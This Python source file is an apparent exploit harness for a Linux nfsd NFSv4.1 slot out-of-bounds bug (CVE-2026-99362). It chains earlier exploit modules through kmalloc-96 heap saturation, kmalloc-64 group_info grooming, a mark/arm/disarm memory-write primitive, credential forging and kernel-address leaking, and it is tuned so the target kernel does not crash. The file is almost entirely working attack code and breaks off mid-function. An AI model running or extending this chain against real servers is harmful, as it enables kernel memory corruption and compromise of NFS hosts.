#!/usr/bin/env python3
"""tf2_chain.py -- TF-C: same-guest E2E harness that reaches P5 then P1..P4
*without killing the kernel* (CVE-2026-99362, nfsd NFSv4.1 slot OOB).

Runtime shim only: zf_exploit4.py, zf_exploit5.py, chain2.py, slide*.py and
tf_e2e_patch.py are imported and left untouched.  Everything the mission asks
for is a *new* subclass + a few monkey-patches on the imported module object.

Corrections carried in this file (each one is a measured bug)
------------------------------------------------------------
C1  NON-DESTRUCTIVE DISCOVERY.  zf_exploit4's mark-then-arm writes 47 bytes
    into Succ(w); on a page that is not fully ours that is a write into a live
    kernel object (measured: 5/6 E2E boots died).  Ported from
    zf_exploit5.SafeChain: `fill96` (saturate kmalloc-96 so a session cannot
    share a page with a live object) + per-victim GUARD + SACRIFICE (free a
    whole slab page so the victim's 42 slots fill it completely) + the
    `discover_pair` seqid fix (a disarm leaves Succ.sl_seqid = 0, the next
    store must send 1).

C2  STRICT PAGE PURITY (len(bad) == 0).  zf_exploit5.py:410 tolerates
    `len(bad) <= 1`; the tolerated writer is what hit an `ip_map`-shaped sunrpc
    cache entry and panicked (sunrpc_begin_cache_remove_entry+0x11).  Here a
    victim is only usable when the 42 writers are accounted for *exactly*:
    41 mark-proven pairs + the single writer whose successor is the page's
    64-byte tail (0xF60's successor).  Anything else (a vetoed mark, an
    ambiguous mark, a second tail, a short pair count) -> bad > 0 -> the
    session is abandoned BEFORE any arm and a fresh guard+sacrifice+victim is
    built.

C3  WINDOW ORIGIN.  do_replay() returns `full[:4096]` where `full` is the whole
    RPC reply; the measured window origin is `reply offset 80`
    (24 RPC hdr + 12 compound + 44 SEQUENCE op; tf_inpage_findings.md §1,
    calibration 2297/2297, 3 boots).  Every parser (slot_records at
    SUCC_IN_PAYLOAD + 0x60j, next_page_off, page+1) assumes the origin is
    t+0x47, so the blob must be `full[80:80+4096]`; the old slice is shifted by
    80 B, which is why the E2E runs saw `0 words` and `0 (sid,idx) mapped`.
    `--win-off auto` re-calibrates it from the wire (grid 0x19+0x60j).

C4  XDR + RECLAIM_COMPLETE.  tf_e2e_patch's shim is applied on import:
    big-endian readers for the wire (kernel structs inside the blob stay
    little-endian, they are read with chain2.d32), Client.seq starts at 0, and
    `reclaim_complete()` sends the real OP_RECLAIM_COMPLETE (58) -- the
    zf_exploit4 method is a bare SEQUENCE, which leaves the client in grace and
    makes every OPEN answer 10013.

C5  PAIRS ONLY ON STORE_OK + seqid initialised even when a prime fails.
    A mark store that answers 10076 is a REPLAY (nothing was copied): it is a
    veto, never a pair.  Every store is booked from the wire status; a 10076 on
    a *store* heals the map to sq+1 (the slot already holds sq) instead of
    poisoning the pair.  `prime_*` writes seqid[(sid,idx)] even when the prime
    fails, so slot 0 can never keep sending 0 (the t02 `10076/10076`).

C6  DEEP SLIDE WINDOW.  `arm_any` arms the first mark-proven pair, which can be
    shallow (page1_bytes 89..2297 measured).  In `--slide-mode ident` the
    victim is primed with its 14-gid identity, so the first replay calibrates
    the page (analyse_window: base vote + 0x60 grid) and the window is then
    re-armed at the deepest legal anchor (succ_off = 0xEA0 -> 3815 B of page+1
    instead of 167 B).  Every window is logged with n_words, page1_bytes, the
    page-class histogram and the vote.

Gates: P0 (bootstrap) / FILL / P5 (slide) / P1 (victim) / P2 (anchor) /
P3 (arm at ARM_OFF) / OPEN / P4 (page hunt) / P6 (free + landing) /
P7 (three-free reclaim) / P8 (preflight + trigger, --until p8 only).

usage:
  sudo -n python3 tf2_chain.py 10.0.3.50 2049 --smoke --fill 128
  sudo -n python3 tf2_chain.py 10.0.3.50 2049 --until p4 --fill 1024 \\
      --slide-victims 60 --jsonl out.jsonl --log out.log
"""
import argparse
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
for _p in (ROOT, HERE):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import chain2 as C2                                                # noqa: E402
import zf_exploit4 as Z4                                           # noqa: E402
import tf_e2e_patch                                                # noqa: E402,F401
                                       # ^ import side effect: BE XDR shim,
                                       #   Client.seq=0, real RECLAIM_COMPLETE
try:
    import tf2_slide as SLIDE_MOD      # TF-A's one-window vote (if delivered)
except Exception:                                                  # noqa: BLE001
    SLIDE_MOD = None
try:
    import zf_exploit5 as Z5                                       # noqa: E402
except Exception as _exc:                                          # noqa: BLE001
    Z5 = None
    print("[!] zf_exploit5 import failed (%r): SafeChain logic is ported "
          "in this file anyway" % (_exc,))

WIN_OFF = 80                    # C3: window origin inside the RPC reply
WIN_OFF_CANDIDATES = (80, 0, 24, 56, 64, 88)
DISARM_OK = (0, 10067)          # the 100-byte disarm copy really landed


def need(cond, fmt, *a):
    return Z4.need(cond, fmt, *a)


# ---------------------------------------------------------------------------
# C3: the only patch to zf_exploit4 -- the blob origin
# ---------------------------------------------------------------------------
def _do_replay(self, sid, t, seqid=None, label="replay"):
    """zf_exploit4.Chain.do_replay, with the measured +80 window origin and the
    hard "pure read" gate kept intact (wire status exactly 11002)."""
    cands = [seqid] if seqid is not None else [Z4.MARKSEQ, 0]
    off = int(getattr(self, "win_off", WIN_OFF) or 0)
    for sq in cands:
        st, _body, full = self.cn.sequence(sid, sq, 1, t, label=label)
        if st == Z4.E_MISORDERED:
            continue
        if st != Z4.E_REPLAY_CACHE:
            raise C2.Refuse("%s of slot %s (seqid %#x) -> %s: the kernel took "
                            "the STORE path, free_svc_cred() on the forged "
                            "cred is fatal" % (label, t, sq,
                                               Z4.status_name(st)))
        need(len(full) >= off + Z4.BLOB_MIN,
             "%s of slot %s returned %d B, not >= %d: not the forged window",
             label, t, len(full), off + Z4.BLOB_MIN)
        blob = full[off:off + Z4.BLOB_LEN]
        need(len(blob) >= Z4.BLOB_MIN,
             "%s: window %d B at +%d, need >= %d", label, len(blob), off,
             Z4.BLOB_MIN)
        return blob, sq
    return None, None


Z4.Chain.do_replay = _do_replay


# ---------------------------------------------------------------------------
# slab instrumentation (verification only: the exploit never reads it)
# ---------------------------------------------------------------------------
SLAB_NAMES = ("kmalloc-96", "kmalloc-64")


def slabinfo(names=SLAB_NAMES):
    """active/total objects per cache, from /proc/slabinfo (instrument)."""
    out = {}
    try:
        with open("/proc/slabinfo") as fh:
            for line in fh:
                f = line.split()
                if f and f[0] in names:
                    out[f[0]] = dict(active=int(f[1]), total=int(f[2]),
                                     free=int(f[2]) - int(f[1]))
    except OSError:
        pass
    return out


# ---------------------------------------------------------------------------
# page+1 word census (log only: never a decision)
# ---------------------------------------------------------------------------
def word_census(blob, off):
    """Classify the qwords of blob[off:] -- text (pass-1 band), module, heap,
    zero, other.  The slide vote is decided by slide3.py; this is the
    explanation for the operator."""
    c = dict(total=0, text=0, module=0, heap=0, zero=0, other=0)
    if off is None or off < 0 or off >= len(blob):
        return c
    for o in range(off, len(blob) - 7, 8):
        q = struct.unpack_from("<Q", blob, o)[0]
        c["total"] += 1
        if q == 0:
            c["zero"] += 1
        elif C2.KTEXT <= q < Z4.SLIDE_WIN[1]:
            c["text"] += 1
        elif Z4.SLIDE_WIN[1] <= q < 0xFFFFFFFFC3800000:
            c["module"] += 1
        elif 0xFFFF800000000000 <= q < 0xFFFFFFFF00000000:
            c["heap"] += 1
        else:
            c["other"] += 1
    return c


# ---------------------------------------------------------------------------
# the in-page route (TF-2 b9 / TF-6): no P4, no page base
# ---------------------------------------------------------------------------
GI_IN_RECORD = C2.SL_CRED + C2.CR_GROUP_INFO      # 0x10 -> blob+0x29+0x60j


def inpage_triplets(blob, succ_off, nslots=None):
    """A/S/T straight from the wire: every visible record above the armed
    successor carries an ABSOLUTE `cr_group_info`; three successors at
    P, P+0x40, P+0x80 are one conn + two owner-name slots in ONE LIFO run.
    Returns (triplets, map gi->page_off).  Pure function, no address from
    outside the window."""
    nslots = Z4.SLOTS_PER_PAGE if nslots is None else int(nslots)
    recs = {}
    for j in range(nslots):
        o = Z4.SUCC_IN_PAYLOAD + C2.SLOT_STRIDE * j
        if o + GI_IN_RECORD + 8 > len(blob):
            break
        gi = Z4.q64(blob, o + GI_IN_RECORD)
        if not C2.canon(gi):
            continue
        recs[gi] = succ_off + C2.SLOT_STRIDE * (j + 1)
    out = []
    for P, off in sorted(recs.items()):
        offs = [recs.get(P + Z4.C64 * k) for k in range(3)]
        if None in offs:
            continue
        if offs != [offs[0] + C2.SLOT_STRIDE * k for k in range(3)]:
            continue
        out.append(dict(A=P, S=P + Z4.C64, T=P + Z4.C64 * 2,
                        offs=offs, note="one kmalloc-64 LIFO run"))
    return out, recs


class Chain5(Z4.Chain):
    """zf_exploit4.Chain + the SafeChain discovery (C1), the strict purity gate
    (C2), the corrected seqid booking (C5) and the deep slide window (C6)."""

    def __init__(self, p, log=print):
        Z4.Chain.__init__(self, p, log=log)
        wo = getattr(p, "win_off", WIN_OFF)
        self.win_off = WIN_OFF if wo == "auto" else int(wo or 0)
        self.gi_groom_sids = []
        self.poisoned = set()        # (sid, writer) whose disarm never landed
        self.gi_slots = set()        # (sid, idx) whose cred is GROUP_INFO
        self.seqid_sweeps = 0
        # SafeChain state (ported from zf_exploit5.SafeChain)
        self.fill_n = int(getattr(p, "fill", 0) or 0)
        self.sacrifice_on = bool(getattr(p, "sacrifice", True))
        self.guard_on = bool(getattr(p, "guard", True))
        self.discover_fix = True
        self.fill_scan = int(getattr(p, "fill_scan", 4) or 0)
        self.fill_sids, self.guard_sids = [], []
        self.fill_rpcs = self.sacrifices = self.sacrifice_fail = 0
        self.filler_marks = self.filler_probes = 0
        self.foreign = {}
        # TF-C bookkeeping
        self.gates = []              # [{gate, ok, secs, why}]
        self.slide_windows_log = []  # one dict per dedicated window
        self.page_audits = []        # one dict per victim page
        self.arms_ok = self.arms_fail = 0
        self.stores_10076 = self.stores_ok = self.prime_fail = 0
        self.reprime_fail = 0
        self.win_off_tried = []
        self.pl_rule = getattr(p, "slide_rule", "r4x3")

    # -- logging ------------------------------------------------------------
    def gate(self, name, ok, secs=None, why=""):
        rec = dict(gate=name, ok=bool(ok), secs=None if secs is None
                   else round(secs, 2), why=why)
        self.gates.append(rec)
        self.log("[GATE] %-5s %s%s", name, "PASS" if ok else "FAIL",
                 (" -- " + why) if why else "")
        return rec

    def step(self, name, fn, *a, **kw):
        """strict=True in kw: a falsy return is a failure (p2_anchor/p3_arm/
        p4_target return False instead of raising)."""
        strict = kw.pop("strict", False)
        t0 = time.time()
        try:
            r = fn(*a, **kw)
            if strict and not r:
                self.gate(name, False, time.time() - t0, "returned %r" % (r,))
                return False, r
            self.gate(name, True, time.time() - t0)
            return True, r
        except (C2.Refuse, Z4.Abort, OSError) as exc:
            self.gate(name, False, time.time() - t0, str(exc))
            return False, None

    def first_fail(self):
        for g in self.gates:
            if not g["ok"]:
                return g["gate"]
        return None

    # -- C1: heap saturation (ported from zf_exploit5.SafeChain) ------------
    def fill96(self, n=None, why=""):
        n = self.fill_n if n is None else int(n)
        if n <= 0:
            return 0
        t0, made = time.time(), 0
        for _ in range(n):
            try:
                sid, cached, reqs = self.cn.create_session(
                    self.p.maxresp_cached, self.p.victim_slots, "fill")
            except Exception as exc:                          # noqa: BLE001
                self.log("[F] fill stopped after %d session(s): %r", made, exc)
                break
            if made == 0:
                need(cached == self.p.maxresp_cached
                     and reqs >= self.p.victim_slots,
                     "filler: granted cached=%d maxreqs=%d (need %d/%d)",
                     cached, reqs, self.p.maxresp_cached, self.p.victim_slots)
            self.fill_sids.append(sid)
            self.fill_rpcs += 1
            made += 1
        sl = slabinfo()
        self.log("[F] kmalloc-96 fill: %d x %d-slot session(s) in %.2fs (%d "
                 "filler session(s) live)%s", made, self.p.victim_slots,
                 time.time() - t0, len(self.fill_sids),
                 (" -- " + why) if why else "")
        self.log("[F] slabinfo: %s", " ".join(
            "%s active=%d total=%d free=%d" % (k, v["active"], v["total"],
                                               v["free"])
            for k, v in sorted(sl.items())) or "unreadable")
        self.rd["slab"] = sl
        self.rd.setdefault("fill", []).append(
            dict(made=made, total=len(self.fill_sids),
                 seconds=round(time.time() - t0, 2), why=why))
        return made

    def ensure_saturated(self, rounds=3, why=""):
        """Safety (not a decision): a mark into a mixed kmalloc-96 page writes
        47 B into a live kernel object -- measured panics are a sunrpc cache
        entry (do_cache_clean) and an armed successor's GROUP_INFO.  The audit
        is post-hoc, so saturation is established BEFORE any mark: fill until
        /proc/slabinfo says kmalloc-96 has no free object."""
        for k in range(rounds):
            sl = slabinfo().get("kmalloc-96") or {}
            if not sl or sl.get("free", 1) <= 0:
                if k:
                    self.log("[F] kmalloc-96 saturated after %d extra fill "
                             "round(s) %s", k, why)
                return True
            self.log("[F] kmalloc-96 has %d free object(s) %s: filling again",
                     sl["free"], why)
            self.fill96(why="saturation round %d %s" % (k + 1, why))
        sl = slabinfo().get("kmalloc-96") or {}
        if sl.get("free", 0) > 0:
            self.log("[!] kmalloc-96 still has %d free object(s): a mixed "
                     "victim page is possible (the audit will gate it, but a "
                     "mark may already have landed)", sl["free"])
            self.rd["risks"].append("kmalloc-96 not saturated: %d free"
                                    % sl["free"])
        return False

    def gi_groom(self, n=None, label=""):
        """Make page+1 a group_info page.

        The victim's 42 group_infos can only land in page+1 if they come from a
        kmalloc-64 slab page allocated *right after* the victim's slot page.
        SLUB only allocates a new page when the cache has no free object, so
        `n` throwaway 42-prime sessions first fill every partial kmalloc-64
        page; the victim's primes then trigger a fresh page, which the buddy
        hands out immediately after the (freshly recycled) slot page.
        Measured effect: see --gi-groom in tf2_chain_findings.md."""
        n = int(getattr(self.p, "gi_groom", 0) if n is None else n)
        made = 0
        for _ in range(max(0, n)):
            try:
                gs, _c, _r = self.cn.create_session(self.p.maxresp_cached,
                                                    self.p.victim_slots,
                                                    "gigroom")
                gi = self.new_ident("x%04d" % self.ident_n)
                self.gi_groom_sids.append(gs)
                made += self.prime_victim(gs, self.p.victim_slots, gi)
            except Exception as exc:                          # noqa: BLE001
                self.log("[Gi] gi-groom stopped: %r", exc)
                break
        if made:
            self.log("[Gi] gi-groom %s: %d throwaway group_info(s) in %d "
                     "session(s) (fills every partial kmalloc-64 page)", label,
                     made, len(self.gi_groom_sids))
        return made

    def sacrifice(self, label=""):
        if not self.sacrifice_on:
            return False
        try:
            sid, _c, _r = self.cn.create_session(
                self.p.maxresp_cached, self.p.victim_slots, "sacrifice")
        except Exception as exc:                              # noqa: BLE001
            self.sacrifice_fail += 1
            self.log("[S] sacrifice CREATE failed (%s): continuing", exc)
            return False
        try:
            st, body, _f = self.cn.call([Z4.p32(Z4.OP_DESTROY) + sid],
                                        label="sacrifice_destroy")
            s2, ops = Z4.walk(body)
        except Exception as exc:                              # noqa: BLE001
            self.sacrifice_fail += 1
            self.log("[S] sacrifice DESTROY failed (%s): session left alive", exc)
            return False
        if not (st == Z4.E_OK and ops and not ops[0][1]):
            self.sacrifice_fail += 1
            self.log("[S] sacrifice DESTROY -> %s/%s: session left alive",
                     Z4.status_name(st), Z4.status_name(s2))
            return False
        self.sacrifices += 1
        return True

    def new_vehicle(self, tag):
        """P6 forge vehicle on a clean kmalloc-96 page.

        zf_exploit4.new_vehicle() does a bare CREATE_SESSION; on a dirty cache
        the 42 slots straddle two pages (measured: 42 slots, 14 pairs, 19
        vetoed, "two successors share one page offset").  Use the same guard +
        gi_groom + sacrifice recipe as the victim so the vehicle fills one
        fresh page and its mark-proven map is a bijection.
        """
        if getattr(self, "guard_on", False):
            try:
                gsid, _c, _r = self.cn.create_session(
                    self.p.maxresp_cached, self.p.victim_slots, "guard")
                self.guard_sids.append(gsid)
            except Exception as exc:                          # noqa: BLE001
                self.log("[G] vehicle guard CREATE failed (%s): continuing", exc)
        self.gi_groom(label="vehicle")
        if getattr(self, "sacrifice_on", False):
            self.sacrifice("vehicle")
        return super().new_vehicle(tag)

    def new_slot_session(self, cached, maxreqs, label):
        if self.guard_on:
            try:
                gsid, _c, _r = self.cn.create_session(
                    self.p.maxresp_cached, self.p.victim_slots, "guard")
                self.guard_sids.append(gsid)
            except Exception as exc:                          # noqa: BLE001
                self.log("[G] guard CREATE failed (%s): continuing", exc)
        self.gi_groom(label=label)
        if self.sacrifice_on:
            self.sacrifice(label)
        return self.cn.create_session(cached, maxreqs, label)

    def scan_fillers(self, newest=None, label=""):
        newest = self.fill_scan if newest is None else int(newest)
        heap = self.fill_sids + self.guard_sids
        todo = heap[-newest:] if newest > 0 else []
        hits = 0
        for sid in todo:
            for k in range(self.p.victim_slots):
                self.filler_probes += 1
                st = self.cn.sequence(sid, Z4.MARKSEQ, 1, k,
                                      label="fillprobe")[0]
                if st == Z4.E_FALSE_RETRY:
                    hits += 1
        if hits:
            self.filler_marks += hits
            self.log("[F] %d marked filler slot(s) in the newest %d filler "
                     "session(s) %s (leaked, never destroyed)", hits, len(todo),
                     label)
        return hits

    # -- C5: seqid booked from the wire, always -----------------------------
    def store(self, sid, idx, tag, label="store", succ=None, succ_idx=None):
        """C5 + C7.  C7: a SEQUENCE that *succeeds* on a slot whose
        sl_cred.cr_group_info is GROUP_INFO runs put_group_info() in
        nfsd4_sequence_done and takes a write page fault on
        fffffe0000000008 (measured: Oops in nfsd4_sequence_done+0xb4).  Such a
        slot is an ARM's successor; it may only be replayed (the replay path
        returns before sequence_done) or disarmed through its own writer, so a
        store on it is refused here instead of killing the kernel."""
        need((sid, idx) not in self.gi_slots,
             "refusing a %d-byte store on slot %s: its cred is GROUP_INFO (an "
             "armed successor); put_group_info() there is the measured PF",
             len(tag), idx)
        succ = self.succ_of(sid) if succ is None else succ
        proven = (succ_idx is not None) or self.proven(sid, idx)
        Z4.assert_store_safe(tag, proven, "store on slot %s (%s)" % (idx, label))
        need((sid, idx) not in self.tainted,
             "store on slot %s whose cred is GROUP_INFO", idx)
        off = self.offmap.get((sid, idx))
        if off is not None and Z4.reply_len(len(tag)):
            need(Z4.copy_fits(off, Z4.reply_len(len(tag))),
                 "a %d-byte copy from slot %s (offset %#x) would cross into "
                 "the next page", Z4.reply_len(len(tag)), idx, off)
        sq = Z4.next_seqid(self.seqid, sid, idx)
        st = self.cn.sequence(sid, sq, 1, idx, tag=tag, label=label)[0]
        if st in Z4.STORE_OK:
            self.stores_ok += 1
            self.seqid[(sid, idx)] = sq + 1
            self.resync(sid, idx, len(tag), succ_idx, succ)
        elif st == Z4.E_FALSE_RETRY:
            # C5: 10076 == the slot already holds `sq` and nfsd replayed the
            # cache: nothing was copied.  Heal the map instead of leaving the
            # pair dead (this is what produced 12 arms for 420 marks).
            self.stores_10076 += 1
            self.seqid[(sid, idx)] = sq + 1
        return st

    @staticmethod
    def classify_mark(status, hits):
        """C5: a pair is only ever a *store* (0 or 10067).  10076 copied
        nothing, so it can never prove a pair."""
        if status not in Z4.STORE_OK:
            return dict(kind="veto", why="the mark store did not land (%s)%s"
                        % (Z4.status_name(status),
                           ": 10076 is a replay, nothing was copied"
                           if status == Z4.E_FALSE_RETRY else ""))
        if len(hits) == 1:
            return dict(kind="pair", succ=hits[0])
        if not hits:
            return dict(kind="tail", why="no slot of this session answered "
                        "10076: the 0xF60 writer or a foreign successor -- no "
                        "store ever")
        return dict(kind="ambiguous", why="%d slots answered 10076: cannot "
                    "attribute the mark" % len(hits))

    def discover_pair(self, sid, w, nslots, succ=None):
        """zf_exploit5's corrected discovery (disarm leaves Succ.sl_seqid = 0,
        the next store must send 1), with the C5 veto rule."""
        succ = self.succ_of(sid) if succ is None else succ
        r = self.mark(sid, w, nslots)
        if r["kind"] != "pair":
            self.veto.setdefault(sid, set()).add(w)
            if r["kind"] == "tail":
                self.foreign.setdefault(sid, set()).add(w)
            self.log("[D] w=%s: %s (status=%s hits=%s)", w, r.get("why"),
                     Z4.status_name(r.get("status")), r.get("hits"))
            return None
        t = r["succ"]
        succ[w] = t
        self.seqid[(sid, t)] = r["q"]
        st = self.store(sid, w, Z4.build_disarm(), "disarm", succ_idx=t)
        need(st in Z4.STORE_TOLERANT, "disarm of successor %s through %s failed "
             "(%s)", t, w, Z4.status_name(st))
        self.disarmed.setdefault(sid, {})[t] = True
        self.pairs.setdefault(sid, []).append((w, t))
        v = Z4.seqid_after_store(Z4.ARM_L)
        self.seqid[(sid, t)] = ((v or 0) + 1) & 0xFFFFFFFF
        self.log("[D] mark w=%s -> succ %s (STORE_OK, 68 B copy); disarmed "
                 "through w, next seqid on succ=%#x", w, t,
                 self.seqid[(sid, t)])
        return t

    # -- C5/C7: the seqid map holds sl_seqid+1 (what a STORE must send) ------
    def resync(self, sid, idx, taglen, succ_idx=None, succ=None):
        """zf_exploit4.resync stores the RAW value the copy wrote (sl_seqid),
        but next_seqid() feeds a store, which needs sl_seqid+1.  The raw value
        makes every later store on that slot answer 10063 (or take the replay
        branch): this is a second, independent cause of "arms for 420 marks"."""
        succ = self.succ_of(sid) if succ is None else succ
        t = succ_idx if succ_idx is not None else succ.get(idx)
        v = Z4.seqid_after_store(taglen)
        if t is not None and v is not None:
            self.seqid[(sid, t)] = (v + 1) & 0xFFFFFFFF
            return v
        return None

    def store_sweep(self, sid, idx, tag, label, succ_idx=None):
        """A store whose seqid map may be stale (the slot was somebody's
        successor).  Every wrong seqid is an inert 10063, so sweeping the four
        candidates costs at most 4 RPC and cannot store anything twice."""
        need((sid, idx) not in self.gi_slots,
             "store_sweep on slot %s whose cred is GROUP_INFO", idx)
        cands = [Z4.next_seqid(self.seqid, sid, idx), 1, Z4.MARKSEQ + 1, 0,
                 Z4.MARKSEQ]
        st = None
        for k, cand in enumerate(cands):
            self.seqid[(sid, idx)] = cand
            st = Z4.Chain.store(self, sid, idx, tag, label, None, succ_idx)
            if st in Z4.STORE_TOLERANT:
                if k:
                    self.seqid_sweeps += 1
                    self.log("[s] %s on slot %s needed seqid #%d (%#x) -> %s",
                             label, idx, k, cand, Z4.status_name(st))
                return st
        return st

    def arm_candidate(self, sid, w):
        """zf_exploit4.arm_candidate with C5/C7: the sweep, the +1 invariant
        and the GROUP_INFO bookkeeping of the successor."""
        t = self.succ_of(sid).get(w)
        need(t is not None, "the two-store arm needs a mark-proven successor "
             "(slot %s)", w)
        need((sid, w) not in self.gi_slots,
             "the writer %s of the pair %s->%s is an armed successor "
             "(GROUP_INFO): refusing to store on it", w, w, t)
        off = self.offmap.get((sid, w))
        need(off is None or Z4.copy_fits(off, Z4.ARM_COPY),
             "a 100-byte arm from slot %s (offset %#x) would spill", w, off)
        self.arms += 1
        ap = Z4.arm_plan()
        sent = [(lb, self.store_sweep(sid, w, tag, lb, succ_idx=t))
                for lb, tag in ap["plan"]]
        Z4.assert_replayable(ap["pred"], "arm of pair %s->%s" % (w, t))
        need(sent[0][1] in Z4.STORE_OK and sent[1][1] in Z4.STORE_OK,
             "arm of pair %s->%s was not stored (%s / %s)", w, t,
             Z4.status_name(sent[0][1]), Z4.status_name(sent[1][1]))
        need(self.seqid.get((sid, t)) == (Z4.MARKSEQ + 1) & 0xFFFFFFFF,
             "the arm left succ next-seqid %#x, not %#x (the 42-byte copy's "
             "sl_seqid + 1)", self.seqid.get((sid, t)),
             (Z4.MARKSEQ + 1) & 0xFFFFFFFF)
        self.gi_slots.add((sid, t))       # C7: the successor's cred is forged
        self.armed_log.append(dict(sid=sid, w=w, t=t, succ=self.succ_of(sid)))
        return dict(sent=sent, pred=ap["pred"], q=Z4.MARKSEQ)

    # -- C5: primes book their seqid even when they fail --------------------
    def _prime(self, sid, idx, cred, label="prime"):
        if (sid, idx) in self.gi_slots:
            self.log("[!] prime refused on slot %s: cred is GROUP_INFO", idx)
            self.reprime_fail += 1
            return None
        sq = Z4.next_seqid(self.seqid, sid, idx)
        st = self.cn.sequence(sid, sq, 0, idx, cred=cred, label=label)[0]
        if st == Z4.E_MISORDERED and sq != 1:
            st = self.cn.sequence(sid, 1, 0, idx, cred=cred,
                                  label=label + "-retry")[0]
            sq = 1
        self.seqid[(sid, idx)] = sq + 1
        if st != Z4.E_OK:
            self.prime_fail += 1
        return st

    def prime_victim(self, sid, n, ident):
        ok = 0
        for i in range(n):
            st = self._prime(sid, i, Z4.cred_unix(ident.uid(i), 0,
                                                  ident.gids(i)))
            ok += st == Z4.E_OK
        return ok

    def prime_null(self, sid, n):
        ok = 0
        for i in range(n):
            ok += self._prime(sid, i, None) == Z4.E_OK
        return ok

    # -- C2: the purity audit ----------------------------------------------
    # -- armour: a disarm that does not land is a time bomb ----------------
    def disarm_sid(self, sid, quiet=True):
        """Disarm every armed writer of ONE session until the copy really lands
        (0 or 10067).  10076/10063/10055 copy nothing, so they leave the
        successor marked (gi=GROUP_INFO) and the session must then never be
        destroyed -- it is logged as poisoned instead of being called clean."""
        mine = [a for a in self.armed_log
                if a["sid"] == sid and a.get("w") is not None]
        left = []
        for a in mine:
            st, done = None, False
            if (sid, a["w"]) in self.gi_slots:
                # C7: the writer itself is an armed successor; storing on it is
                # the measured page fault.  Never attempt it.
                self.log("[!] writer w=%s is itself an armed successor "
                         "(GROUP_INFO): disarm impossible through it", a["w"])
                self.poisoned.add((sid, a["w"]))
                left.append(a)
                continue
            try:
                st = self.store_sweep(sid, a["w"], Z4.build_disarm(), "disarm",
                                      succ_idx=a.get("t"))
            except (C2.Refuse, OSError):
                st = None
            if st in DISARM_OK:
                done = True
            if done:
                self.disarmed.setdefault(sid, {})[a.get("t")] = True
                self.gi_slots.discard((sid, a.get("t")))
            else:
                left.append(a)
                self.poisoned.add((a["sid"], a["w"]))
                self.log("[!] DISARM FAILED for w=%s (succ %s): %s -- the slot "
                         "keeps gi=GROUP_INFO, its session must never be "
                         "destroyed", a["w"], a.get("t"), Z4.status_name(st))
        ids = {id(x) for x in mine}
        self.armed_log = [x for x in self.armed_log if id(x) not in ids] + left
        if not quiet:
            self.log("[!] disarmed %d/%d slot(s) of session %s",
                     len(mine) - len(left), len(mine), sid.hex())
        return len(left)

    def disarm_pair(self, w, why="reject", sid=None):
        """zf_exploit4.disarm_pair with the C5 sweep and the C7 bookkeeping
        (the successor leaves gi_slots only when the copy really landed)."""
        sid = self.vsid if sid is None else sid
        t = self.succ.get(w)
        st = None
        try:
            st = self.store_sweep(sid, w, Z4.build_disarm(), "disarm-" + why,
                                  succ_idx=t)
        except (C2.Refuse, OSError) as exc:
            self.log("[!] disarm of %s->%s failed: %s", w, t, exc)
            st = None
        if st in DISARM_OK:
            if t is not None:
                self.disarmed.setdefault(sid, {})[t] = True
                self.gi_slots.discard((sid, t))
        elif t is not None:
            self.poisoned.add((sid, w))
        self.armed_log = [x for x in self.armed_log
                          if not (x["sid"] == sid and x["w"] == w)]
        return st

    def disarm_anchor(self, a):
        """zf_exploit4.disarm_anchor with the same discipline."""
        if not a or a.get("w") is None:
            return
        sid = a["sid"]
        st = None
        try:
            st = self.store_sweep(sid, a["w"], Z4.build_disarm(), "disarm",
                                  succ_idx=a.get("t"))
        except (C2.Refuse, OSError) as exc:
            self.log("[!] disarm of writer %s failed: %s", a["w"], exc)
            return
        if st in DISARM_OK:
            self.disarmed.setdefault(sid, {})[a.get("t")] = True
            self.gi_slots.discard((sid, a.get("t")))
        else:
            self.poisoned.add((sid, a["w"]))
        self.armed_log = [x for x in self.armed_log
                          if not (x["sid"] == sid and x["w"] == a["w"])]
        if sid == self.vsid and a.get("t") is not None:
            try:
                self.reprime(sid, a["t"], self.ident)
            except (C2.Refuse, OSError) as exc:
                self.log("[!] re-prime of slot %s failed: %s", a["t"], exc)

    def disarm_all(self, quiet=False):
        """Same discipline as disarm_sid, over every session that has an armed
        writer (zf_exploit4.disarm_all treats 10076 as success: it is not)."""
        sids = sorted({a["sid"] for a in self.armed_log
                       if a.get("w") is not None})
        left = 0
        for sid in sids:
            left += self.disarm_sid(sid, quiet=True)
        if not quiet:
            self.log("[!] disarm_all: %d session(s), %d slot(s) left armed",
                     len(sids), left)
        if self.armed:
            self.armed["disarmed"] = (left == 0)
        return left

    def audit_page(self, sid, succ, n):
        """bad == 0 is the only usable outcome.

        A saturated 42-slot page has exactly one writer whose successor is not
        one of our slots: the writer at 0xF60, whose successor is the page's
        64-byte tail (the mark never leaves the page).  Every other "tail"
        writer, every vetoed mark and every ambiguous mark means the page is
        not fully ours -> bad > 0 -> never arm, rebuild the victim."""
        tails = sorted(self.foreign.get(sid, ()))
        veto = sorted(self.veto.get(sid, ()))
        pairs = sum(1 for v in succ.values() if v is not None)
        amb = [w for w in range(n)
               if succ.get(w) is None and w not in self.veto.get(sid, ())
               and w not in self.foreign.get(sid, ())]
        bad = (len([w for w in veto if w not in self.foreign.get(sid, ())])
               + max(0, len(tails) - 1) + (0 if pairs == n - 1 else 1))
        rec = dict(sid=sid.hex(), slots=n, pairs=pairs, tail=len(tails),
                   veto=len(veto), ambiguous=len(amb),
                   tail_writers=[int(x) for x in tails],
                   veto_writers=[int(x) for x in veto], bad=bad,
                   ok=(bad == 0))
        self.page_audits.append(rec)
        self.log("[A] page audit %s: pairs=%d/%d tail=%d veto=%d amb=%d -> "
                 "bad=%d %s", sid.hex(), pairs, n - 1, len(tails), len(veto),
                 len(amb), bad, "PURE" if rec["ok"] else "MIXED (abandon)")
        return rec

    def unmark_all(self, sid, n):
        """Hygiene: give every disarmed slot a free-path-safe cred again
        (empty tag, AUTH_NULL).  A disarmed slot already has gi=0; this keeps
        the seqid map honest before the session is abandoned.

        A slot whose disarm did NOT land still carries gi=GROUP_INFO: a fresh
        SEQUENCE there would free it (put_group_info on the cpu_entry_area) and
        is exactly the crash we are avoiding, so it is skipped."""
        made = 0
        for idx in range(n):
            if (sid, idx) in self.poisoned or (sid, idx) in self.gi_slots:
                continue
            try:
                if self._prime(sid, idx, None) == Z4.E_OK:
                    made += 1
            except (C2.Refuse, OSError):
                self.reprime_fail += 1
        return made

    # -- P1 with the C2 gate and a rebuild loop -----------------------------
    def p1_victim_strict(self, index=0):
        n = self.p.victim_slots
